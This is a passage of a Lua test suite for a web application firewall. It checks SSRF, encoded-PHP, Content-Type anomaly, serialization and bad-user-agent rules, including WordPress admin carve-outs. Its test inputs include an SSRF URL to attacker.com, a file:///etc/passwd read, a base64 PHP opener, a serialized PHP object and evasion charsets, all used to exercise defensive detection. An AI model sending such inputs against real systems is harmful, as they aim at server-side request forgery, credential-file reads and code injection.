  local hit2, reason2 = waf.check(fresh_ctx({
    uri  = "/page",
    args = "url=ftp://attacker.com/x",
  }))
  check(hit2 == true,                            "77d: ssrf — SSRF_FTP on public path must still fire")
  check(reason2 == "WAF_SSRF:SSRF_FTP",          "77d: ssrf — exact tag SSRF_FTP (got " .. tostring(reason2) .. ")")

  -- SSRF_FILE on /wp-admin/ — must still fire (only SSRF_FTP is carved out).
  local hit3, reason3 = waf.check(fresh_ctx({
    uri  = "/wp-admin/admin.php",
    args = "page=foo&path=file:///etc/passwd",
  }))
  check(hit3 == true,                            "77d: ssrf — SSRF_FILE on /wp-admin/ must still fire")
  check(reason3 == "WAF_SSRF:SSRF_FILE",         "77d: ssrf — exact tag SSRF_FILE (got " .. tostring(reason3) .. ")")
end

-- ── Test 77e: rule_php_encoded_opener — /wp-admin/ carve-out (F11 split) ---
-- WPCode / Code Snippets / Insert PHP Code Snippet plugins save admin-authored
-- PHP snippets via /wp-admin/admin-ajax.php; the plugin JS base64-encodes the
-- snippet, so a LEGIT save carries `PD9waHA…` (438). The old carve-out
-- suppressed both openers on ALL /wp-admin/. But admin-ajax.php / admin-post.php
-- are reachable PRE-auth (nopriv actions), so audit F11 keeps 438 VISIBLE there
-- at LOGONLY (detect-only, no enforcement — the edge can't tell a WPCode save
-- from a nopriv attack). 437 stays suppressed; authenticated /wp-admin/ keeps
-- both carved out; non-/wp-admin/ still enforces at the configured tier.
local function opener_ctx(uri, body)
  return fresh_ctx({
    uri = uri, method = "POST", body = body,
    headers = { ["content-type"] = "application/x-www-form-urlencoded" },
  })
end
local B64 = "PD9waHAgZWNobyAnaGVsbG8nOw=="          -- base64 "<?php echo 'hello';" -> 438
local URLENC = "code=%3C%3Fphp%20echo%20'x'%3B%20%3F%3E"  -- url-encoded "<?php" -> 437
do
  disable_all_rules()
  waf.set_rule("rule_php_encoded_opener_b64", "challenge")  -- global tier for 438
  waf.set_rule("rule_php_encoded_opener", "challenge")      -- global tier for 437

  -- 438 base64 on the PRE-AUTH admin-ajax.php / admin-post.php surface: recorded
  -- but DOWNGRADED to logonly (no challenge/block) during the F11 burn-in.
  for _, uri in ipairs({ "/wp-admin/admin-ajax.php", "/wp-admin/admin-post.php" }) do
    local hit, reason, _ttl, action = waf.check(opener_ctx(uri, "snippet=" .. B64))
    check(hit == true,                             "77e: 438 recorded on pre-auth " .. uri)
    check(action == "logonly",                     "77e: 438 is logonly (not challenge) on pre-auth " .. uri)
    check(reason == "WAF_BACKDOOR:B64_PHP_OPENER",  "77e: 438 tag on " .. uri)
  end

  -- 437 (FP-prone url/entity form) stays fully suppressed on /wp-admin/,
  -- including the pre-auth endpoints — the legit WPCode-save FP fix holds.
  for _, uri in ipairs({ "/wp-admin/admin-ajax.php", "/wp-admin/admin-post.php" }) do
    check(waf.check(opener_ctx(uri, URLENC)) == false,
          "77e: 437 stays suppressed on pre-auth " .. uri)
  end

  -- Authenticated /wp-admin/ (not a pre-auth endpoint) keeps 438 carved out.
  check(waf.check(opener_ctx("/wp-admin/options.php", "x=" .. B64)) == false,
        "77e: 438 suppressed on authenticated /wp-admin/options.php")

  -- Public (non-/wp-admin/) path still ENFORCES 438 at the configured tier.
  local hit2, reason2, _t2, action2 = waf.check(opener_ctx("/uploads/process.php", "file=" .. B64))
  check(hit2 == true,                                "77e: 438 on public path still fires")
  check(action2 == "challenge",                      "77e: 438 on public path enforces (challenge)")
  check(reason2 == "WAF_BACKDOOR:B64_PHP_OPENER",    "77e: exact tag (got " .. tostring(reason2) .. ")")
end

-- ── Test 78: rule_content_type_anomaly — quoted WebKit boundary must NOT fire
-- RFC 2045 allows the boundary parameter to be a quoted-string. Production
-- log review (2026-05) found cPanel webmail emitting
-- `Content-Type: multipart/form-data; boundary="----WebKitFormBoundary..."`
-- with literal surrounding quotes (35 confirmed FPs). The detector must
-- strip the quotes before validating the boundary value.
do
  disable_all_rules()
  waf.set_rule("rule_content_type_anomaly", "logonly")

  local hit = waf.check(fresh_ctx({
    headers = {
      ["Content-Type"] = 'multipart/form-data; boundary="----WebKitFormBoundaryx8jO2oVc6SWP3Sad"',
    },
  }))
  check(hit == false, "78: quoted WebKit boundary — must not fire CT_BAD_BOUNDARY")
end

-- ── Test 78b (F15): RFC 2046 `bcharsnospace` boundaries must NOT fire.
-- The validator previously allowed only [A-Za-z0-9._-], so server-to-server
-- MIME producers that use the RFC-legal `=` / `+` / `/` / `:` / `(` / `)` chars
-- were flagged — JavaMail (`----=_Part_0_…`), Python email (`====…==`),
-- SOAP/Axis. Those non-browser clients cannot solve a JS challenge, so rule 604
-- broke the POST. The class now matches bcharsnospace exactly; chars OUTSIDE it
-- still fire (see Test 79).
do
  disable_all_rules()
  waf.set_rule("rule_content_type_anomaly", "challenge")

  local function fires_bad_boundary(ct)
    local _, reason = waf.check(fresh_ctx({ headers = { ["Content-Type"] = ct } }))
    return (reason and tostring(reason):find("CT_BAD_BOUNDARY", 1, true) ~= nil) and true or false
  end

  -- RFC-legal boundaries — must NOT fire.
  for _, ct in ipairs({
    'multipart/related; boundary="----=_Part_0_123.456"',        -- JavaMail (=)
    'multipart/mixed; boundary="===============1234567890=="',   -- Python email (=)
    'multipart/related; boundary="MIME_boundary:12/34"',         -- SOAP (: /)
    'multipart/signed; boundary="aaa+bbb"',                      -- (+)
    'multipart/mixed; boundary="(embed)bnd"',                    -- ( )
    'multipart/form-data; boundary=----WebKitFormBoundary7MA4',  -- browser alnum
  }) do
    check(fires_bad_boundary(ct) == false,
          "78b: RFC-legal boundary must NOT fire — " .. tostring(ct:match("boundary=(.*)$")))
  end

  -- Chars OUTSIDE bcharsnospace — must STILL fire (anti-evasion preserved).
  for _, ct in ipairs({
    "multipart/form-data; boundary=aaa@bbb",   -- @ outside bcharsnospace
    "multipart/form-data; boundary=a$b~c",     -- $ ~ outside bcharsnospace
  }) do
    check(fires_bad_boundary(ct) == true,
          "78b: non-RFC boundary must fire — " .. tostring(ct:match("boundary=(.*)$")))
  end
end

-- ── Test 79: rule_content_type_anomaly — a real malformed boundary still fires
-- Negative-of-the-negative: confirm the bad-boundary check still works on a
-- value that genuinely contains forbidden characters (`<` is outside RFC 2046
-- bcharsnospace, the allowed set after F15; the value capture stops at
-- space/comma/semicolon, so embedding `<` mid-token forces the validator to
-- reject it).
do
  disable_all_rules()
  waf.set_rule("rule_content_type_anomaly", "challenge")

  local hit, reason = waf.check(fresh_ctx({
    headers = {
      ["Content-Type"] = "multipart/form-data; boundary=foo<bar>baz",
    },
  }))
  check(hit == true,
        "79: malformed boundary 'foo<bar>' — fires (reason=" .. tostring(reason) .. ")")
end

-- ── Test 79b: rule_content_type_anomaly — charset allowlist (Greek + national)
-- The charset check exists to stop a WAF-evasion where a charset the WAF can't
-- decode but the backend can (EBCDIC/UTF-7/UTF-16) smuggles an exploit past the
-- raw-byte scan. The allowlist previously held only Latin + Chinese, so a legit
-- Greek / national-charset form or API POST was challenged (rule 604). Safe =
-- ASCII-superset (exploit metachars stay at their ASCII bytes); dangerous =
-- EBCDIC / UTF-7 / UTF-16.
do
  disable_all_rules()
  waf.set_rule("rule_content_type_anomaly", "challenge")

  local function ct_charset(cs)
    local _, reason = waf.check(fresh_ctx({
      headers = { ["Content-Type"] = "application/x-www-form-urlencoded; charset=" .. cs },
    }))
    -- Coerce to a real boolean (a nil reason must compare == false, not nil).
    return (reason and tostring(reason):find("CT_CHARSET", 1, true) ~= nil) and true or false
  end

  -- Legit ASCII-superset charsets must NOT be challenged.
  for _, cs in ipairs({
    "iso-8859-7", "windows-1253", "iso8859-7", "greek",   -- Greek (ISO, Windows, no-dash, alias)
    "utf-8", "windows-1251", "koi8-r",                     -- Cyrillic
    "iso-8859-9", "windows-1254",                          -- Turkish
    "windows-1255", "windows-1256",                        -- Hebrew, Arabic
    "shift_jis", "euc-kr", "big5", "tis-620",              -- CJK / Thai
  }) do
    check(ct_charset(cs) == false, "79b: legit charset '" .. cs .. "' must NOT fire CT_CHARSET_BYPASS")
  end

  -- Real evasion charsets must STAY flagged.
  for _, cs in ipairs({ "ibm037", "cp500", "cp875", "utf-7", "utf-16", "utf-16le", "utf-32" }) do
    check(ct_charset(cs) == true, "79b: evasion charset '" .. cs .. "' must fire CT_CHARSET_BYPASS")
  end

  -- Quoted value must not dodge the check: `charset="ibm037"` still fires,
  -- while a quoted legit charset still passes.
  local _, qreason = waf.check(fresh_ctx({
    headers = { ["Content-Type"] = 'application/x-www-form-urlencoded; charset="ibm037"' },
  }))
  check(qreason and tostring(qreason):find("CT_CHARSET", 1, true) ~= nil,
        "79b: quoted evasion charset must still fire CT_CHARSET_BYPASS")
  local qok = waf.check(fresh_ctx({
    headers = { ["Content-Type"] = 'text/html; charset="windows-1253"' },
  }))
  check(qok == false, "79b: quoted legit Greek charset must NOT fire")
end

-- ── Test 80: rule_serialize — Office namespace + Koha CCL must NOT fire ─────
-- Production log review (2026-05) found two FPs in 41K events that share a
-- common pattern: `o:` + `:"` appearing in unrelated positions in a URL.
-- Office HTML namespace (`<o:p class="">`) pasted from Word, and Koha OPAC
-- CCL search syntax (`q=ccl=an:"167" and au: Haese`). The detector must
-- require a digit length-marker between the colons (real format is
-- `O:N:"ClassName"`).
do
  disable_all_rules()
  waf.set_rule("rule_serialize", "challenge")

  -- Microsoft Office HTML namespace — Italian-paste-from-Word pattern
  local hit1 = waf.check(fresh_ctx({
    args = 'q=%3Co%3Ap+class%3D%22%22%3E%3C%2Fo%3Ap%3E',
  }))
  check(hit1 == false, "80a: Office <o:p class=''> — must not fire SER_O")

  -- Koha CCL OPAC search (e.g. www.gamestop.ca FP)
  local hit2 = waf.check(fresh_ctx({
    args = 'q=ccl%3Dan%3A%22167%22+and+au%3A+Haese',
  }))
  check(hit2 == false, "80b: Koha CCL 'au: Haese' — must not fire SER_C")
end

-- ── Test 81: rule_serialize — real PHP serialized object still fires ─────────
do
  disable_all_rules()
  waf.set_rule("rule_serialize", "challenge")

  -- O:8:"stdClass":1:{s:1:"a";i:1;}
  local hit, reason, _ttl, _action, _hits, waf_rule_id = waf.check(fresh_ctx({
    args = 'data=O%3A8%3A%22stdClass%22%3A1%3A%7Bs%3A1%3A%22a%22%3Bi%3A1%3B%7D',
  }))
  check(hit == true,                                      "81: real PHP serialize — hit=true")
  check(reason and reason:sub(1, 13) == "WAF_SERIALIZE", "81: real PHP serialize — reason prefix")
  check(waf_rule_id == 306,                              "81: real PHP serialize — rule_id=306")
end

-- ── Regression: BAD_UA score=99 hard-blocks, explicit logonly stays audit ──
do
  disable_all_rules()
  waf.set_rule("rule_bad_ua", "challenge")

  local hit, reason, ttl, action, hits, rule_id = waf.check(fresh_ctx({
    headers = { ["User-Agent"] = "sqlmap/1.5.0" },
  }))
  check(hit == true,                                "bad_ua score99 — hit=true")
  check(reason == "WAF_BAD_UA:UA_SQLMAP:score=99", "bad_ua score99 — exact reason")
  check(action == "block",                         "bad_ua score99 — action=block")
  check(ttl == waf.get_config().block_ttl_sec,      "bad_ua score99 — block ttl")
  check(rule_id == 201,                             "bad_ua score99 — rule id 201")
  check(hits and hits[1] and hits[1].action == "block", "bad_ua score99 — hits entry block")

  disable_all_rules()
  waf.set_rule("rule_bad_ua", "logonly")
  local hit2, _r2, _t2, action2 = waf.check(fresh_ctx({
    headers = { ["User-Agent"] = "sqlmap/1.5.0" },
  }))
  check(hit2 == true,          "bad_ua score99 logonly — hit=true")
  check(action2 == "logonly",  "bad_ua score99 logonly — override preserved")
end

if fails > 0 then
  io.stderr:write(string.format("\n%d severity test(s) failed\n", fails))
  os.exit(1)
end
print("ok: cfm_waf severity-aggregation tests")
